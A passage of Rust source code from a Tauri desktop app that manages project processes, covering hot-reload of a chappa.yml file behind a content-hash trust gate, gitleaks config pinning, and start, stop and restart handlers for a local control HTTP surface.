                ScanConfigSource::of(root, &yml).as_ref(),
                &crate::stack_trust::command_scripts(root, &yml.processes),
            );
            (!is_trusted(&hash)).then(|| crate::stack_trust::UNTRUSTED_REFUSAL.to_owned())
        }
    }
}

/// Start the named live processes again (a stack runner whose trusted
/// definition changed). Callers hold the lock.
fn relaunch_locked(
    inner: &mut Inner,
    registry: &Registry,
    app: &AppHandle,
    projects: Arc<Mutex<Inner>>,
    id: u32,
    names: &[String],
) {
    let Some(root) = inner.runtimes.get(&id).map(|r| r.root.clone()) else {
        return;
    };
    let settings = inner.launch_settings();
    for name in names {
        let record = begin_command_run(inner, id, name);
        let sources = inner.sources.clone();
        let Some(proc) = inner
            .runtimes
            .get_mut(&id)
            .and_then(|r| r.processes.get_mut(name))
        else {
            continue;
        };
        proc.lifecycle.on(ProcessEvent::Stop, now_ms());
        proc.generation += 1;
        if let Err(e) = spawn_process(
            registry,
            app,
            projects.clone(),
            &sources,
            id,
            name,
            root.clone(),
            &settings,
            proc,
            record,
        ) {
            log::warn!(
                "`{name}` did not start again under its newly trusted stack definition: {e}"
            );
            proc.lifecycle.on(ProcessEvent::SpawnFailed, now_ms());
            emit_status(app, id, name, ProcessStatus::Failed, None, proc.term_id);
        }
    }
    if !names.is_empty() {
        inner.notify_changed();
    }
}

/// Emit `project://yml_reloaded` — the frontend re-fetches the rows on
/// `error: null`, or shows the reason and disables mutations otherwise
/// (`problem` describes it: the line, a hint, the content hash that failed).
fn emit_reloaded(
    app: &AppHandle,
    project_id: u32,
    error: Option<&project_model::file_problem::FileProblem>,
    trust_pending: bool,
    trust_prompt: Option<&crate::trust_prompt::TrustPrompt>,
    trust_hash: &str,
) {
    let _ = app.emit(
        "project://yml_reloaded",
        &serde_json::json!({
            "project_id": project_id,
            "error": error.map(|p| p.message.as_str()),
            "problem": error,
            "trust_pending": trust_pending,
            "trust_prompt": trust_prompt,
            "trust_hash": trust_hash,
        }),
    );
}

/// Reload one open project, applying the diff:
/// - parse failure (SYNC only) → `load_error` set, nothing restarted, nothing
///   removed;
/// - removed → stopped and dropped;
/// - added → fresh (never started) runtime;
/// - changed spawn inputs → def replaced, restart_when_changed watcher
///   rebuilt, and — only if LIVE — restarted in place (same term id and
///   frames channel, the auto_restart respawn path);
/// - policy-only change (`auto_start`/`auto_restart`/unknown keys) → def
///   replaced, process left running;
/// - untouched → untouched. Order follows the source.
///
/// The process SOURCE follows the sync regime. Sync ON loads (and
/// trusts) the project file — the trust gate guards
/// imported auto-start/command changes. Native-only loads from the STORE, never the
/// yml: there is no trust gate (the store is the user's own edits by
/// construction) and no yml watcher, so `trusted` is always true and a store
/// read can never fail to load.
fn reload_locked(
    inner: &mut Inner,
    registry: &Registry,
    app: &AppHandle,
    projects: Arc<Mutex<Inner>>,
    id: u32,
) {
    let Some(root) = inner.runtimes.get_mut(&id).map(|r| {
        // Something in the project changed; its worktree list may have too.
        r.worktrees = None;
        r.root.clone()
    }) else {
        return;
    };
    let settings = inner.launch_settings();
    // The process source is chappa.yml, always — load it, hash it,
    // and gate on trust.
    let (yml, _, bytes) = match ProjectYml::load_with_bytes(&root) {
        Ok(loaded) => loaded,
        Err(e) => {
            if let Some(runtime) = inner.runtimes.get_mut(&id) {
                runtime.load_error = Some(e.clone());
            }
            let problem = project_model::file_problem::describe(
                project_model::file_problem::FileKind::Project,
                &root.join(project_model::yml::CHAPPA_YML_NAME),
                &e,
            );
            emit_reloaded(app, id, Some(&problem), false, None, "");
            return;
        }
    };
    let stacks = crate::stack_trust::stack_sources(&root, &yml.processes);
    let scan = ScanConfigSource::of(&root, &yml);
    let scripts = crate::stack_trust::command_scripts(&root, &yml.processes);
    let content_paths = covered_paths(&root, &scripts, &stacks);
    let new_hash = crate::stack_trust::project_trust_hash(
        &project_model::yml::trust_file_hash(&bytes),
        &stacks,
        scan.as_ref(),
        &scripts,
    );
    let trust_hash = new_hash.clone();
    // Trust is per CONTENT HASH, not a one-time
    // gate at open. Content we have not confirmed — an external edit, an
    // editor, a git pull — must never be EXECUTED by a reload; the gate
    // re-arms instead.
    let previous = inner
        .runtimes
        .get_mut(&id)
        .and_then(|r| r.loaded_bytes.replace(bytes.clone()));
    let store = inner.store.as_mut().unwrap();
    let trusted = trusted_content(store, id, &new_hash)
        || carry_trust_across_rename(
            store,
            id,
            previous.as_deref(),
            &bytes,
            &new_hash,
            &stacks,
            scan.as_ref(),
            &scripts,
        );
    follow_file_name(store, id, yml.name.as_deref());
    let new_defs = yml.processes;
    // The file is an import: the store's working copy follows the rows
    // shown. Trust stays on the content hash above.
    if let Err(e) = project_model::native::note_loaded(inner.store.as_mut().unwrap(), id, &new_defs)
    {
        log::warn!("reload project {id}: working copy not updated: {e}");
    }
    let mut held_back: Vec<String> = Vec::new();
    let runtime = inner.runtimes.get_mut(&id).unwrap();
    runtime.load_error = None;
    runtime.yml_hash = new_hash;
    let mut old = std::mem::take(&mut runtime.processes);
    let old_defs: IndexMap<String, ProcessDef> = old
        .iter()
        .map(|(n, p)| (n.clone(), p.def.clone()))
        .collect();
    let diff = writeback::diff_processes(&old_defs, &new_defs);
    let undeclared = undeclared_sources(old_defs.iter().map(|(n, d)| (n.as_str(), d)), |name| {
        new_defs.get(name).is_some_and(ProcessDef::is_source)
    });
    let declared: Vec<String> = new_defs
        .iter()
        .filter(|(_, d)| d.is_source())
        .map(|(n, _)| n.clone())
        .collect();

    let mut processes = IndexMap::new();
    for (name, def) in new_defs {
        let proc = match old.shift_remove(&name) {
            None => fresh_runtime(&root, def),
            Some(mut proc) => {
                if diff.changed.contains(&name) {
                    proc.def = def;
                    // New patterns → new watcher. The old consumer thread ends
                    // when the old watcher drops; the next spawn arms a new one.
                    proc.watcher = None;
                    proc.watcher_rx = None;
                    proc.watcher_started = false;
                    let (watcher, rx) = watcher_for(&root, &proc.def);
                    proc.watcher = watcher;
                    proc.watcher_rx = rx;
                    let live = proc.term_id.is_some()
                        && matches!(
                            proc.lifecycle.status(),
                            ProcessStatus::Starting | ProcessStatus::Running
                        );
                    if live && !trusted {
                        // Untrusted new definition of a RUNNING process: stop
                        // it (the old command must not keep running under a
                        // definition the user never saw) and hold the restart
                        // until the gate is answered.
                        held_back.push(name.clone());
                        let status = proc.lifecycle.on(ProcessEvent::Stop, now_ms());
                        proc.generation += 1;
                        proc.stopping = false;
                        if let Some(term_id) = proc.term_id.take() {
                            registry.close(term_id);
                            source_gone(
                                &inner.sources,
                                &root,
                                &name,
                                &proc.def,
                                "was stopped until its new definition is trusted",
                            );
                        }
                        emit_status(app, id, &name, status, proc.exit_code, None);
                    } else if live {
                        // Validate the new spec BEFORE touching the running
                        // process: a bad working_dir must leave the old
                        // command running with its true status, not report
                        // Failed over a still-live child.
                        match build_spec(&proc.def, &root, &settings) {
                            Err(e) => {
                                log::warn!(
                                    "reload: `{name}` keeps running on its old definition — the new one does not spawn: {e}"
                                );
                            }
                            Ok(_) => {
                                proc.lifecycle.on(ProcessEvent::Stop, now_ms());
                                proc.generation += 1;
                                let record = begin_command_run(inner, id, &name);
                                let sources = inner.sources.clone();
                                if let Err(e) = spawn_process(
                                    registry,
                                    app,
                                    projects.clone(),
                                    &sources,
                                    id,
                                    &name,
                                    root.clone(),
                                    &settings,
                                    &mut proc,
                                    record,
                                ) {
                                    log::warn!("reload: restart of `{name}` failed: {e}");
                                    proc.lifecycle.on(ProcessEvent::SpawnFailed, now_ms());
                                    emit_status(
                                        app,
                                        id,
                                        &name,
                                        ProcessStatus::Failed,
                                        None,
                                        proc.term_id,
                                    );
                                }
                            }
                        }
                    }
                } else if diff.policy_only.contains(&name) {
                    proc.def = def;
                }
                proc
            }
        };
        processes.insert(name, proc);
    }
    // Whatever is left in `old` was removed from the file: stop it.
    for (name, mut proc) in old {
        proc.generation += 1;
        proc.watcher = None;
        proc.watcher_rx = None;
        if let Some(term_id) = proc.term_id.take() {
            registry.close(term_id);
            source_gone(
                &inner.sources,
                &root,
                &name,
                &proc.def,
                "was removed from chappa.yml",
            );
        }
    }
    settle_undeclared(&inner.sources, &root, undeclared, trusted, &declared);
    let mut processes = processes;
    let mut relaunch = if trusted {
        trust_stack_definitions(&mut processes, &stacks)
    } else {
        Vec::new()
    };
    // The project's own gitleaks config: re-pinned when trusted; while not,
    // the old pin stays (the scans see the file differ and fall back).
    let prev_pin = inner.runtimes[&id].scan_config.clone();
    let scan_pin = next_scan_pin(&prev_pin, scan.as_ref(), trusted);
    for n in pin_scan_config(&mut processes, &scan_pin) {
        if !relaunch.contains(&n) {
            relaunch.push(n);
        }
    }
    if let Some(s) = scan.as_ref().and_then(|s| s.problem().map(|p| (s, p))) {
        log::warn!(
            "{}: secretScan.config {} is not used: {}",
            root.display(),
            s.0.rel,
            s.1
        );
    }
    // A changed stack definition always asks, even when no command of the
    // file itself would start; so does a changed gitleaks config, shown
    // with what changed since it was last trusted.
    let trust_prompt = if trusted {
        None
    } else {
        project_prompt(
            inner.store.as_ref(),
            id,
            &root,
            &processes,
            &held_back,
            &stacks,
            &scripts,
            scan.as_ref(),
            yml.broker.as_ref(),
            Some(&bytes),
            false,
        )
    };
    {
        let app_handle = inner.app.clone();
        let rt = inner.runtimes.get_mut(&id).unwrap();
        rt.scan_config = scan_pin;
        rt.scan_config_watcher = scan_config_watcher_for(
            app_handle.clone(),
            projects.clone(),
            registry.clone(),
            id,
            rt.scan_config_watcher.take(),
            &rt.scan_config,
        );
        rt.content_watchers = content_watchers_for(
            app_handle,
            projects.clone(),
            registry.clone(),
            id,
            std::mem::take(&mut rt.content_watchers),
            &content_paths,
        );
    }
    // Commands the file added are records too (no write when nothing is new).
    let names: Vec<String> = processes.keys().cloned().collect();
    if let Err(e) = inner
        .store
        .as_mut()
        .unwrap()
        .ensure_command_record_ids(id, &names)
    {
        log::warn!("reload project {id}: command record ids not assigned: {e}");
    }
    inner.runtimes.get_mut(&id).unwrap().processes = processes;
    relaunch_locked(inner, registry, app, projects.clone(), id, &relaunch);
    // The diff may have stopped, restarted, added or dropped processes.
    inner.notify_changed();
    emit_reloaded(app, id, None, !trusted, trust_prompt.as_ref(), &trust_hash);
}

/// The `chappa.yml` watcher: ONE file, non-recursive, the shared 500ms
/// debounce. `for_chappa_yml`, NOT `new` — the restart matcher's own-artifact
/// exclusion covers the project file itself, and with `new` this watcher
/// filtered out every event it was armed for (found live 2026-08-31; external
/// edits never hot-reloaded).
fn yml_watcher_for(root: &Path) -> Option<(RestartWatcher, Receiver<()>)> {
    let matcher = ChangeMatcher::for_chappa_yml(root.to_path_buf());
    RestartWatcher::start_with_mode(root.to_path_buf(), matcher, RecursiveMode::NonRecursive).ok()
}

/// Per open project: each debounced `chappa.yml` change reloads it. Ends when
/// the project's `yml_watcher` drops (close/remove/reopen/shutdown).
fn start_yml_reload_consumer(
    projects: Arc<Mutex<Inner>>,
    registry: Registry,
    app: AppHandle,
    id: u32,
    rx: Receiver<()>,
) {
    std::thread::spawn(move || {
        while rx.recv().is_ok() {
            let mut inner = match projects.lock() {
                Ok(inner) => inner,
                Err(_) => return,
            };
            if inner.shutting_down {
                return;
            }
            // Our own write-back already reloaded under the
            // lock; the watcher's echo of that write carries the same content
            // hash and is skipped, so the frontend sees ONE reload per edit.
            // A load error keeps the runtime hash stale, so retries still run.
            // The bytes are compared too: an edit of a command's `notify:`
            // leaves the trust hash as it was, and must still reach the rows.
            let same_content = inner.runtimes.get(&id).is_some_and(|r| {
                r.load_error.is_none()
                    && crate::stack_trust::trust_hash_on_disk(&r.root)
                        .is_some_and(|h| h == r.yml_hash)
                    && r.loaded_bytes
                        .as_deref()
                        .map(project_model::hash::content_hash)
                        == project_model::hash::file_content_hash(
                            &r.root.join(project_model::yml::CHAPPA_YML_NAME),
                        )
            });
            if same_content {
                continue;
            }
            reload_locked(&mut inner, &registry, &app, projects.clone(), id);
        }
    });
}

/// Start one process. The frontend supplies the frames Channel (per-terminal
/// webview artifact); the process then runs via the execution profile with its
/// working_dir/env resolved. Idempotent: starting an already-live process is a
/// no-op returning its existing term id. A start of a command that is still
/// stopping waits for the stop to finish, off the main thread.
#[tauri::command]
pub async fn start_project_process(
    app: AppHandle,
    registry: State<'_, Registry>,
    projects: State<'_, Projects>,
    id: u32,
    name: String,
    frames: Channel<InvokeResponseBody>,
) -> Result<u32, String> {
    let (registry, projects) = (registry.inner().clone(), projects.inner().clone());
    tauri::async_runtime::spawn_blocking(move || {
        start_process(&app, &registry, &projects, id, name, frames).map_err(String::from)
    })
    .await
    .map_err(|e| e.to_string())?
}

/// Stop one process. Idempotent: stopping a non-running process is a no-op
/// success (measured, 0.7.1), and a stopped process never auto-restarts.
/// Answers at once: `stopping: true` while a live command gets its grace
/// period (the row's events say when it is over). `force` is Force stop.
#[tauri::command]
pub fn stop_project_process(
    app: AppHandle,
    registry: State<'_, Registry>,
    projects: State<'_, Projects>,
    id: u32,
    name: String,
    force: Option<bool>,
) -> Result<StopAnswer, String> {
    let stopping = stop_process(
        &registry,
        &app,
        &projects,
        id,
        &name,
        force.unwrap_or(false),
    )?;
    Ok(StopAnswer { stopping })
}

/// The answer to a stop: whether a clean stop is under way.
#[derive(Debug, Clone, Copy, Serialize)]
pub struct StopAnswer {
    pub stopping: bool,
}

/// Restart one process: stop if live, then start (a stopped process just
/// starts — matches the visible actions). The start waits for the stop to
/// finish, so the new run finds the old one's ports free. Needs a frames
/// Channel because a never-started process has none yet.
#[tauri::command]
pub async fn restart_project_process(
    app: AppHandle,
    registry: State<'_, Registry>,
    projects: State<'_, Projects>,
    id: u32,
    name: String,
    frames: Channel<InvokeResponseBody>,
) -> Result<u32, String> {
    let (registry, projects) = (registry.inner().clone(), projects.inner().clone());
    tauri::async_runtime::spawn_blocking(move || {
        stop_process(&registry, &app, &projects, id, &name, false)?;
        start_process(&app, &registry, &projects, id, name, frames)
    })
    .await
    .map_err(|e| e.to_string())?
    .map_err(String::from)
}

// ---- control surface ---------------------------------------------
//
// The control HTTP server (control_http.rs) drives the SAME lifecycle the
// frontend does, with one schema-forced twist for starts: a spawn needs the
// webview's frames Channel, which Rust cannot fabricate. So `control_start`
// asks the frontend to start the process (`project://start_requested`, the
// exact path a rail click takes) and then waits — bounded — for the runtime
// to show a live term id. Stop is pure Rust. The idempotency rules are the
// ones verbatim: start on live = no-op with the live id, stop on
// non-running = no-op success, restart on stopped = start.

/// One control-surface project row: the stored fields plus whether the
/// project is currently open (only open projects have process runtimes).
#[derive(Debug, Clone, Serialize)]
pub struct ControlProjectDto {
    pub id: u32,
    pub name: String,
    pub path: String,
    pub icon: Option<String>,
    pub open: bool,
    /// Process rows when open (status, term_id, …), empty otherwise.
    pub processes: Vec<ProjectProcessDto>,
}

/// The reply to a control start/stop/restart: the process's current status
/// and term id after the action. `pending` is true when a requested start
/// had not produced a live terminal before the wait ran out (the frontend is
/// busy or gone) — poll `get_project` for the outcome.
#[derive(Debug, Clone, Serialize)]
pub struct ControlLifecycleDto {
    pub project_id: u32,
    pub name: String,
    pub status: &'static str,
    pub term_id: Option<TermId>,
    pub pending: bool,
    /// A clean stop is under way (`status` reads `stopping` meanwhile): the
    /// stop was accepted and finishes on its own.
    pub stopping: bool,
}

impl Projects {
    /// `list_projects` for the control surface: every stored project.
    pub fn control_list(&self) -> Result<Vec<ControlProjectDto>, ControlError> {
        let inner = self.store()?;
        // `store()` guarantees the store is Some; read it without unwrapping
        // under the lock all the same (a panic here poisons the app's whole
        // project state — the review's rule).
        let Some(store) = inner.store.as_ref() else {
            return Ok(Vec::new());
        };
        Ok(store
            .list()
            .iter()
            .map(|p| control_project_dto(&inner, p))
            .collect())
    }

    /// `get_project(id)` for the control surface; unknown id = error.
    pub fn control_get(&self, id: u32) -> Result<ControlProjectDto, ControlError> {
        let inner = self.store()?;
        let project = inner
            .store
            .as_ref()
            .and_then(|store| store.get(id))
            .ok_or_else(|| ControlError::no_project(id))?;
        Ok(control_project_dto(&inner, project))
    }

    /// Stop one process (idempotency: non-running = no-op success). Answers
    /// once the stop is accepted, not after the grace period (`stopping`);
    /// `force` is Force stop.
    pub fn control_stop(
        &self,
        registry: &Registry,
        id: u32,
        name: &str,
        force: bool,
    ) -> Result<ControlLifecycleDto, ControlError> {
        let app = self.app_handle()?;
        stop_process(registry, &app, self, id, name, force)?;
        self.lifecycle_dto(id, name, false)
    }

    /// Start one process. Live → idempotent no-op with its id. Otherwise the
    /// frontend is asked to start it and we wait up to `wait_ms` for the
    /// spawn to register, answering `pending: true` on timeout rather than
    /// failing — the start is still in flight.
    ///
    /// The wait PARKS on [`Inner::changed`] (cleanup: it used to
    /// re-lock the store every 50ms), so the answer lands as soon as the
    /// frontend's spawn registers instead of up to a tick later, and the
    /// request thread costs nothing while it waits. Every write path that
    /// touches term_id/status/generation notifies that condvar; the deadline
    /// remains the backstop.
    ///
    /// Review: the DTO is built from the SAME lock scope that
    /// inspected the process — `lifecycle_dto` re-locks the non-reentrant
    /// store, and calling it while a guard is alive self-deadlocked the
    /// request thread on the very first idempotent start. Nothing here
    /// unwraps under the lock (a panic would poison the store app-wide), and
    /// nothing bumps `generation` before the frontend has acted: every spawn
    /// (and every failed spawn attempt) bumps it itself, so the counter is
    /// only ever advanced by something that actually happened — an unanswered
    /// request must not cancel a pending auto-restart as a side effect.
    pub fn control_start(
        &self,
        id: u32,
        name: &str,
        wait_ms: u64,
    ) -> Result<ControlLifecycleDto, ControlError> {
        let app = self.app_handle()?;
        let before_generation = {
            // A stop of this command finishes first (its ports, its files).
            let inner = wait_stopped(self.store()?, id, name, STOP_WAIT)?;
            let runtime = inner
                .runtimes
                .get(&id)
                .ok_or_else(|| ControlError::not_open(id))?;
            let proc = runtime
                .processes
                .get(name)
                .ok_or_else(|| ControlError::no_process(name, id))?;
            if live_term(proc).is_some() {
                return Ok(lifecycle_dto_of(id, name, proc, false)); // already live
            }
            // Refused here too, before the webview is asked to start it.
            if let Some(why) = project_model::native::folder_unavailable(&runtime.root) {
                return Err(ControlError::NotFound(format!(
                    "cannot start `{name}`: {why}"
                )));
            }
            if !content_trusted(&inner, id) {
                return Err(ControlError::untrusted(name));
            }
            proc.generation
        };
        let _ = app.emit(
            "project://start_requested",
            &serde_json::json!({"project_id": id, "name": name}),
        );
        let deadline = Instant::now() + Duration::from_millis(wait_ms);
        let mut inner = self.store()?;
        loop {
            let proc = inner
                .runtimes
                .get(&id)
                .and_then(|r| r.processes.get(name))
                .ok_or_else(|| {
                    ControlError::NotFound(format!("process `{name}` vanished during start"))
                })?;
            let attempted = proc.generation > before_generation;
            let live = attempted && live_term(proc).is_some();
            // A spawn attempt that already failed is an answer too.
            let failed = attempted && proc.lifecycle.status() == ProcessStatus::Failed;
            if live || failed {
                return Ok(lifecycle_dto_of(id, name, proc, false));
            }
            let remaining = deadline.saturating_duration_since(Instant::now());
            if remaining.is_zero() {
                return Ok(lifecycle_dto_of(id, name, proc, true));
            }
            // Park until a write path signals (or the deadline). The predicate
            // above is re-checked under this same lock on every wake, so a
            // signal cannot be missed and a spurious one is free. Never
            // unwrapped: a poisoned lock is reported, not panicked on.
            let changed = inner.changed.clone();
            inner = match changed.wait_timeout(inner, remaining) {
                Ok((inner, _)) => inner,
                Err(_) => return Err(ControlError::Internal("projects state poisoned".to_owned())),
            };
        }
    }

    /// Review: a control-surface close of a terminal that a
    /// project process OWNS must go through the lifecycle (`stop_process`),
    /// or the runtime keeps a dead `term_id` as "running" forever — start
    /// answers "already live", output 404s, auto_restart never fires. Finds
    /// the owner under one lock, then stops it through the normal path.
    /// `Ok(None)` = no project process owns this terminal; otherwise
    /// whether its clean stop is under way (`Some(false)`: stopped at once,
    /// nothing was running).
    pub fn stop_owner_of_terminal(
        &self,
        registry: &Registry,
        term_id: TermId,
        force: bool,
    ) -> Result<Option<bool>, ControlError> {
        let owner = {
            let inner = self.store()?;
            inner.runtimes.iter().find_map(|(pid, r)| {
                r.processes
                    .iter()
                    .find(|(_, p)| p.term_id == Some(term_id))
                    .map(|(name, _)| (*pid, name.clone()))
            })
        };
        match owner {
            Some((pid, name)) => {
                let app = self.app_handle()?;
                stop_process(registry, &app, self, pid, &name, force).map(Some)
            }
            None => Ok(None),
        }
    }

    /// Restart: stop (no-op when not running) then the start path above.
    pub fn control_restart(
        &self,
        registry: &Registry,
        id: u32,
        name: &str,
        wait_ms: u64,
    ) -> Result<ControlLifecycleDto, ControlError> {
        self.control_stop(registry, id, name, false)?;
        self.control_start(id, name, wait_ms)
    }

    pub fn app_handle(&self) -> Result<AppHandle, ControlError> {
        self.store()?
            .app
            .clone()
            .ok_or_else(|| ControlError::Internal("app handle not initialized".to_owned()))
    }

    fn lifecycle_dto(
        &self,
        id: u32,
        name: &str,
        pending: bool,
    ) -> Result<ControlLifecycleDto, ControlError> {
        let inner = self.store()?;
        let proc = inner
            .runtimes
            .get(&id)
            .and_then(|r| r.processes.get(name))
            .ok_or_else(|| ControlError::no_process(name, id))?;
        Ok(lifecycle_dto_of(id, name, proc, pending))
    }
}

/// The lifecycle answer for a process the caller already holds a reference
/// to (no locking — see `control_start`).
fn lifecycle_dto_of(
    id: u32,
    name: &str,
    proc: &ProcessRuntime,
    pending: bool,
) -> ControlLifecycleDto {
    ControlLifecycleDto {
        project_id: id,
        name: name.to_owned(),
        status: if proc.stopping {
            "stopping"
        } else {
            proc.lifecycle.status().as_str()
        },
        term_id: proc.term_id,
        pending,
        stopping: proc.stopping,
    }
}

fn control_project_dto(inner: &Inner, p: &project_model::projects::Project) -> ControlProjectDto {
    ControlProjectDto {
        id: p.id,
        name: p.name.clone(),
        path: p.path.display().to_string(),
        icon: p.icon.clone(),
        open: inner.runtimes.contains_key(&p.id),
        // Same rows the frontend's project view gets (`process_dtos` is empty
        // for a project that is not open, which is exactly this contract).
        // For a caller of the control surface a process in its grace period
        // reads `stopping`; the webview keys its row off the flag instead.
        processes: process_dtos(inner, p.id)
            .into_iter()
            .map(|mut dto| {
                if dto.stopping {
                    dto.status = "stopping";
                }
                dto
            })
            .collect(),
    }
}

/// The start half of the lifecycle commands; a plain `&Registry` / `&Projects`
/// pair so commands never construct `tauri::State` by hand.
fn start_process(
    app: &AppHandle,
    registry: &Registry,
    projects: &Projects,
    id: u32,
    name: String,
    frames: Channel<InvokeResponseBody>,
) -> Result<u32, ControlError> {
    // A stop of this command finishes first: the new run must find the old
    // one's ports and files released.
    let mut inner = wait_stopped(projects.store()?, id, &name, STOP_WAIT)?;
    // Live check + clone the owned pieces BEFORE taking `&mut proc` (borrow
    // discipline: `spawn_process` needs `&mut ProcessRuntime` and an owned
    // root, never a live `&ProjectRuntime` at the same time).
    let live = inner
        .runtimes
        .get(&id)
        .and_then(|r| r.processes.get(&name))
        .and_then(live_term);
    if let Some(term_id) = live {
        return Ok(term_id); // already live: idempotent
    }
    let root = inner
        .runtimes
        .get(&id)
        .map(|r| r.root.clone())
        .ok_or_else(|| ControlError::not_open(id))?;
    let def = inner
        .runtimes
        .get(&id)
        .and_then(|r| r.processes.get(&name))
        .map(|p| p.def.clone())
        .ok_or_else(|| ControlError::no_process(&name, id))?;
    if let Some(why) = project_model::native::folder_unavailable(&root) {
        return Err(ControlError::NotFound(format!(
            "cannot start `{name}`: {why}"
        )));
    }
    if !content_trusted(&inner, id) {
        return Err(ControlError::untrusted(&name));
    }
    // What the trust covers is read again at the start: a script changed
    // since the content was loaded (its watcher's reload not landed yet)
    // is new content, reloaded through the gate and not run.
    let loaded = inner.runtimes.get(&id).map(|r| r.yml_hash.clone());
    if let Some(now) = crate::stack_trust::trust_hash_on_disk(&root) {
        if loaded.as_deref() != Some(now.as_str()) {
            reload_locked(&mut inner, registry, app, projects.arc(), id);
            return Err(ControlError::untrusted(&name));
        }
    }
    // Read the execution profile + per-actor controls fresh at every
    // start (same borrow discipline — owned clone before `&mut proc`).
    let settings = inner.launch_settings();
    let sources = inner.sources.clone();
    // The run begins only for a spec that can spawn; a failed attempt leaves
    // the record's previous run as it was.
    let spec = build_spec(&def, &root, &settings);
    let record = if spec.is_ok() {
        begin_command_run(&mut inner, id, &name)
    } else {
        None
    };

    let proc = inner
        .runtimes
        .get_mut(&id)
        .and_then(|r| r.processes.get_mut(&name))
        .unwrap();
    proc.channel = Some(frames);
    // A dead-but-registered term (crashed, no auto_restart) lingers in the
    // registry; a user start must not leave it orphaned. Its pump is already
    // finished (the child exited), so closing it under the lock is safe.
    if let Some(term_id) = proc.term_id.take() {
        registry.close(term_id);
    }
    let result = match spec {
        Ok(_) => {
            proc.term_id = None; // force a fresh id on this start
            let spawn = spawn_process(
                registry,
                app,
                projects.arc(),
                &sources,
                id,
                &name,
                root,
                &settings,
                proc,
                record,
            );
            match spawn {
                Ok(term_id) => {
                    proc.backoff.reset();
                    Ok(term_id)
                }
                Err(e) => {
                    proc.lifecycle.on(ProcessEvent::SpawnFailed, now_ms());
                    emit_status(app, id, &name, ProcessStatus::Failed, None, proc.term_id);
                    Err(ControlError::Internal(e))
                }
            }
        }
        Err(e) => {
            // A failed attempt still counts as an attempt: `control_start`
            // waits for the generation to move, and a user action supersedes
            // any scheduled auto-restart the same way a spawn would.
            proc.generation += 1;
            proc.lifecycle.on(ProcessEvent::SpawnFailed, now_ms());
            emit_status(app, id, &name, ProcessStatus::Failed, None, proc.term_id);
            Err(ControlError::Internal(e))
        }
    };
    // Every branch above moved term_id/status/generation — wake `control_start`
    // (which is parked on exactly this) before the guard drops.
    inner.notify_changed();
    result
}

/// The process's terminal WHEN IT COUNTS AS LIVE — the one
/// idempotency rule ("start on live = no-op with the live id"), shared by the
/// frontend start path and `control_start` so the two can never disagree
/// about what "already running" means.
fn live_term(proc: &ProcessRuntime) -> Option<TermId> {
    match proc.lifecycle.status() {
        ProcessStatus::Starting | ProcessStatus::Running => proc.term_id,
        _ => None,
    }
}

/// The stop half of the lifecycle commands; a plain `&Registry` / `&Projects`
/// pair so commands never construct `tauri::State` by hand.
///
/// A live command is stopped cleanly on a thread of its own: it gets an
/// interrupt and the grace period to clean up, the row reads "Stopping…"
/// meanwhile, and it reads stopped once nothing the run started is left.
/// The answer comes at once (`true` = a stop is under way). A second Stop
/// changes nothing; `force` (Force stop) skips what is left of the grace.
/// No lock is held while anything waits on the process.
fn stop_process(
    registry: &Registry,
    app: &AppHandle,
    projects: &Projects,
    id: u32,
    name: &str,
    force: bool,
) -> Result<bool, ControlError> {
    let mut inner = projects.store()?;
    let sources = inner.sources.clone();
    let settings = inner.settings.snapshot();
    let runtime = inner
        .runtimes
        .get_mut(&id)
        .ok_or_else(|| ControlError::not_open(id))?;
    let root = runtime.root.clone();
    let proc = runtime
        .processes
        .get_mut(name)
        .ok_or_else(|| ControlError::no_process(name, id))?;
    if proc.stopping {
        // A restart giving the old run its grace becomes this stop: the
        // run ends as it would have, and nothing starts after it.
        let took_over = proc.restarting.take().is_some();
        if took_over {
            proc.generation += 1;
        }
        let term_id = proc.term_id;
        if took_over {
            inner.notify_changed();
        }
        if force {
            if let Some(term_id) = term_id {
                registry.force_stop(term_id);
            }
        }
        return Ok(true);
    }
    let Some(term_id) = live_term(proc) else {
        // Nothing running: stopped at once (a dead terminal that lingers is
        // closed, after the lock is released).
        let status = proc.lifecycle.on(ProcessEvent::Stop, now_ms());
        proc.generation += 1; // cancels any scheduled auto-restart / watcher respawn
        let term_id = proc.term_id.take();
        if term_id.is_some() {
            source_gone(&sources, &root, name, &proc.def, "was stopped");
        }
        let exit_code = proc.exit_code;
        inner.notify_changed();
        drop(inner);
        if let Some(term_id) = term_id {
            registry.close(term_id);
        }
        emit_status(app, id, name, status, exit_code, None);
        return Ok(false);
    };
    // Cancels any scheduled auto-restart / watcher respawn, and makes this
    // run's exit hook stale: the stop decides how the run ends.
    proc.generation += 1;
    proc.stopping = true;
    let (status, exit_code) = (proc.lifecycle.status(), proc.exit_code);
    let plan = crate::stop_plans::command_stop(&settings, proc.def.stop_grace);
    inner.notify_changed();
    drop(inner);
    emit_process_status(app, id, name, status, exit_code, Some(term_id), true);

    let control = Arc::new(StopControl::new());
    if force {
        control.force();
    }
    let (registry, app, projects, name) = (
        registry.clone(),
        app.clone(),
        projects.clone(),
        name.to_owned(),
    );
    std::thread::spawn(move || {
        let end = registry.close_gracefully(term_id, &plan, control);
        finish_stop(&projects, &app, id, &name, term_id, end);
    });
    Ok(true)
}

/// The stop of `term_id` is over: the row reads stopped (unless something
/// newer replaced the run meanwhile), and a start waiting on it goes ahead.
fn finish_stop(
    projects: &Projects,
    app: &AppHandle,
    id: u32,
    name: &str,
    term_id: TermId,
    end: GracefulStop,
) {
    let Ok(mut inner) = projects.store() else {
        return;
    };
    let sources = inner.sources.clone();
    let Some(runtime) = inner.runtimes.get_mut(&id) else {
        return;
    };
    let root = runtime.root.clone();
    let Some(proc) = runtime.processes.get_mut(name) else {
        return;
    };
    if !proc.stopping || proc.term_id != Some(term_id) {
        return;
    }
    proc.stopping = false;
    proc.term_id = None;
    let status = proc.lifecycle.on(ProcessEvent::Stop, now_ms());
    source_gone(&sources, &root, name, &proc.def, "was stopped");
    let exit_code = proc.exit_code;
    inner.notify_changed();
    drop(inner);
    if let GracefulStop::Ended(end) = end {
        log::info!("`{name}` stopped ({})", end.as_str());
    }
    emit_status(app, id, name, status, exit_code, None);
}

/// Park until the clean stop of `name` (if one is under way) is over, or
/// `timeout` passes. A start after a stop must find the old run's ports and
/// files released.
fn wait_stopped<'a>(
    mut inner: std::sync::MutexGuard<'a, Inner>,
    id: u32,
    name: &str,
    timeout: Duration,
) -> Result<std::sync::MutexGuard<'a, Inner>, ControlError> {
    let deadline = Instant::now() + timeout;
    loop {
        let stopping = inner
            .runtimes
            .get(&id)
            .and_then(|r| r.processes.get(name))
            .is_some_and(|p| p.stopping);
        let remaining = deadline.saturating_duration_since(Instant::now());
